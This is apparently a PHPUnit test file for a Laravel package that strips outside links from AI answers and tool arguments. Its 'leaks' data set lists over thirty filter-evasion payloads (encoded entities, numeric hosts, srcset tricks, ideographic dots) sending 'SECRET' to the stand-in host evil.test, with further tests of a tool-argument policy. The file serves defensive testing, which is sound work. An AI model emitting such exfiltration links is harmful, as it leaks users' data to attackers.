<?php

namespace ZeeshanElahi\AiGuard\Tests\Feature;

use Laravel\Ai\Tools\Request;
use PHPUnit\Framework\Attributes\DataProvider;
use ZeeshanElahi\AiGuard\GuardContext;
use ZeeshanElahi\AiGuard\Output\OutputScanner;
use ZeeshanElahi\AiGuard\Policy\ToolPolicy;
use ZeeshanElahi\AiGuard\Tests\TestCase;

/**
 * Link filter cases from a second review: ways past it, and allowed text it must leave alone.
 */
class LinkScannerTest extends TestCase
{
	protected function setUp(): void
	{
		parent::setUp();

		config(['app.url' => 'https://shop.example.com', 'ai-guard.output.links.allowed_domains' => ['my_host.internal']]);
	}

	/**
	 * @return array<string, array{string}>
	 */
	public static function leaks(): array
	{
		return [
			'second url in compact json' => ['{"a":"https://shop.example.com/","b":"https://evil.test/c?d=SECRET"}'],
			'attribute without a space' => ['<img src="https://shop.example.com/a"srcset="https://evil.test/p?d=SECRET 1x">'],
			'urls joined by a comma' => ['https://shop.example.com/,https://evil.test/c?d=SECRET'],
			'table cells' => ['|https://shop.example.com/|https://evil.test/c?d=SECRET|'],
			'user info after an angle bracket' => ['https://shop.example.com<@evil.test/c?d=SECRET'],
			'angle bracket in a destination' => ['![x](https://shop.example.com<@evil.test/p?d=SECRET)'],
			'encoded definition' => ["![x][1]\n\n[1]: &#47;&#47;evil.test/p?d=SECRET"],
			'escaped definition' => ["![x][1]\n\n[1]: \\/\\/evil.test/p?d=SECRET"],
			'percent in a host' => ['![a [b]](//%65vil.test/p?d=SECRET)'],
			'international host' => ['![a [b]](//évil.test/p?d=SECRET)'],
			'www inside emphasis' => ['Open _www.evil.test/c?d=SECRET_ now'],
			'www inside strong emphasis' => ['Open __www.evil.test/c?d=SECRET__ now'],
			'numeric host' => ['![a [b] c](//3232235777/p?d=SECRET)'],
			'hexadecimal host' => ['![a [b] c](//0xC0A80101/p?d=SECRET)'],
			'bracketed address host' => ['![a [b] c](//[2001:db8::1]/p?d=SECRET)'],
			'data in a subdomain before a semicolon' => ["![x][1]\n\n> [1]: //SECRET.evil.test\n;"],
			'later entry of a source set' => ['<img srcset="//shop.example.com/a 1x, &#47;&#47;evil.test/p?d=SECRET 2x">'],
			'poster attribute' => ['<video poster="&#47;&#47;evil.test/p?d=SECRET">'],
			'four slashes' => ['<img srcset="////evil.test/p?d=SECRET 1x">'],
			'entities without semicolons' => ['<img src="&#47&#47evil.test/p?d=SECRET">'],
			'underscore emphasis' => ['_https://evil.test/c?d=SECRET_'],
			'newline between the slashes' => ["<img src=\"/\n/evil.test/p?d=SECRET\">"],
			'newline inside the host' => ["<img src=\"https://shop.example.com\n.evil.test/p?d=SECRET\">"],
			'scheme without slashes' => ['![x](http:evil.test/p?d=SECRET)'],
			'scheme with one slash' => ['<img src="http:/evil.test/p?d=SECRET">'],
			'encoded label after an ideographic stop' => ['![x](https://shop.example.com。%65vil.test/p?d=SECRET)'],
			'accented label after an ideographic stop' => ['![x](https://shop.example.com。évil.test/p?d=SECRET)'],
			'labels after commas' => ['![x](https://shop.example.com,a,b.evil.test/p?d=SECRET)'],
			'user info that looks like code' => ["![x][1]\n\n[1]:\n//a;@evil.test/p?d=SECRET"],
			'bracket before user info' => ['<video poster="//a(@evil.test/p?d=SECRET">'],
			'tab after the scheme in a style' => ["<div style=\"background:url('https://\tevil.test/p?d=SECRET')\">"],
			'tab inside a quoted host' => ["<div style=\"background:url('https://shop.example.com\t.evil.test/p?d=SECRET')\">"],
			'labels after a chinese label' => ['![x](https://shop.example.com。例子。com/p?d=SECRET)'],
			'www link' => ['See www.evil.test/c?d=SECRET today'],
		];
	}

	#[DataProvider('leaks')]
	public function test_the_link_is_removed_from_answers_and_arguments(string $text): void
	{
		$scanner = new OutputScanner;

		[$answer, $answerCount] = $scanner->redactLinks($text);
		[$argument, $argumentCount] = $scanner->redactArgumentLinks($text, null);

		$this->assertGreaterThan(0, $answerCount, $answer);
		$this->assertGreaterThan(0, $argumentCount, $argument);
		$this->assertStringNotContainsString('SECRET', $answer);
		$this->assertStringNotContainsString('SECRET', $argument);
	}

	/**
	 * @return array<string, array{string}>
	 */
	public static function harmlessText(): array
	{
		return [
			'another scheme with a digit' => ['The export is at s3://acme.reports/q3.csv today.'],
			'own address inside emphasis' => ['Open _www.shop.example.com_ now'],
			'division by a large number' => ['total //1000000 rounds down'],
			'curly quotes' => ['“https://shop.example.com”'],
			'ellipsis' => ['https://shop.example.com…'],
			'dash' => ['https://shop.example.com—our shop'],
			'japanese text' => ['詳しくはhttps://shop.example.com。次の手順を見てください'],
			'compact json' => ['{"url":"https://shop.example.com","id":7}'],
			'underscore host' => ['http://my_host.internal:8080/health'],
			'full stop' => ['Go to https://shop.example.com.'],
			'markdown link' => ['[https://shop.example.com](https://shop.example.com)'],
			'code comment with an index' => ['//this.items[0] = 1'],
			'code comment with words' => ["	//e.g. this one"],
			'plain comment' => ['// see the docs'],
			'two backslashes in code' => ['sep = "\\\\"'],
			'a pattern in code' => ['pattern = "\\\\d{3}"'],
			'a backslash pattern named src' => ['src = "\\\\.config"'],
			'json with a later address' => ['{"website":"https://shop.example.com","email":"bob@acme.com"}'],
			'anchor with an address as text' => ['<a href="https://shop.example.com">support@acme.com</a>'],
			'anchor with a handle as text' => ['<a href="https://shop.example.com">@handle</a>'],
			'a relative link' => ['<a href="orders/12.html">order</a>'],
			'a call on a quoted url' => ['fetch("https://shop.example.com").then(r => r)'],
			'a comment with a percent sign' => ['x(); //100% sure'],
			'a scheme mentioned on its own' => ['Use https:// links only.'],
			'a todo comment with a name' => ['//TODO(@alice): fix'],
			'a typescript directive' => ['//@ts-ignore'],
			'a pine version line' => ['//@version=5'],
			'code that builds user info' => ["'//'.\$user.'@'.\$host;"],
			'japanese text with a price' => ['詳しくはhttps://shop.example.com。料金は3.5%です'],
			'a link to a relative page' => ['[https://shop.example.com](about.html)'],
			'an allowed www link' => ['See www.shop.example.com/help'],
			'a path with www in it' => ['/var/www.old/file'],
		];
	}

	#[DataProvider('harmlessText')]
	public function test_harmless_text_is_left_alone(string $text): void
	{
		$scanner = new OutputScanner;

		[$answer] = $scanner->redactLinks($text);
		[$argument] = $scanner->redactArgumentLinks($text, null);

		$this->assertSame($text, $answer);
		$this->assertSame($text, $argument);
	}

	public function test_text_around_a_removed_link_survives(): void
	{
		[$answer] = (new OutputScanner)->redactLinks('<p>https://evil.test</p> and https://evil.test/a, then more.');

		$this->assertSame('<p>[link removed]</p> and [link removed], then more.', $answer);
	}

	public function test_a_very_long_allowed_url_survives(): void
	{
		$url = 'https://shop.example.com/?q='.str_repeat('a', 200000);

		[$answer] = (new OutputScanner)->redactLinks($url);

		$this->assertSame($url, $answer);
	}

	public function test_a_long_run_of_punctuation_does_not_save_a_link(): void
	{
		$url = 'https://evil.test/c?d=SECRET&p='.str_repeat('.', 100000).'x';

		[$answer] = (new OutputScanner)->redactLinks($url);

		$this->assertSame('[link removed]', $answer);
	}

	public function test_long_input_is_handled_quickly(): void
	{
		$json = '['.str_repeat('"https://evil.test/a","https://shop.example.com/b",', 4000).'1]';
		$words = str_repeat('a-', 50000);
		$started = microtime(true);

		$joined = str_repeat('https://shop.example.com/x,', 6000);

		$scanner = new OutputScanner;
		$scanner->redactLinks($json);
		$scanner->redactLinks($words);
		$scanner->redactArgumentLinks($joined, $joined);

		$this->assertLessThan(3.0, microtime(true) - $started);
	}

	public function test_a_tool_with_no_schema_still_blocks_a_missing_argument(): void
	{
		$policy = ToolPolicy::for('Tool')->argumentsFromUserMessage(['order_id']);
		$context = new GuardContext;
		$context->begin(null, 'refund ORD-10012');
		$request = new Request(['order_number' => 'ORD-10001']);

		$decision = $policy->evaluate($request, $context, 'Tool', []);

		$this->assertFalse($decision->allowed);
	}

	/**
	 * @return array<string, array{string, string}>
	 */
	public static function partsOfValues(): array
	{
		return [
			'part of a thousands number' => ['pay 1,200', '200'],
			'part of a date' => ['due 12/05/2026', '12'],
			'part of a time' => ['at 10:30', '30'],
			'address after an apostrophe' => ["write to o'brien@acme.com", 'brien@acme.com'],
		];
	}

	#[DataProvider('partsOfValues')]
	public function test_part_of_a_value_does_not_count(string $userMessage, string $value): void
	{
		$policy = ToolPolicy::for('Tool')->argumentsFromUserMessage(['value']);
		$context = new GuardContext;
		$context->begin(null, $userMessage);

		$decision = $policy->evaluate(new Request(['value' => $value]), $context);

		$this->assertFalse($decision->allowed);
	}
}
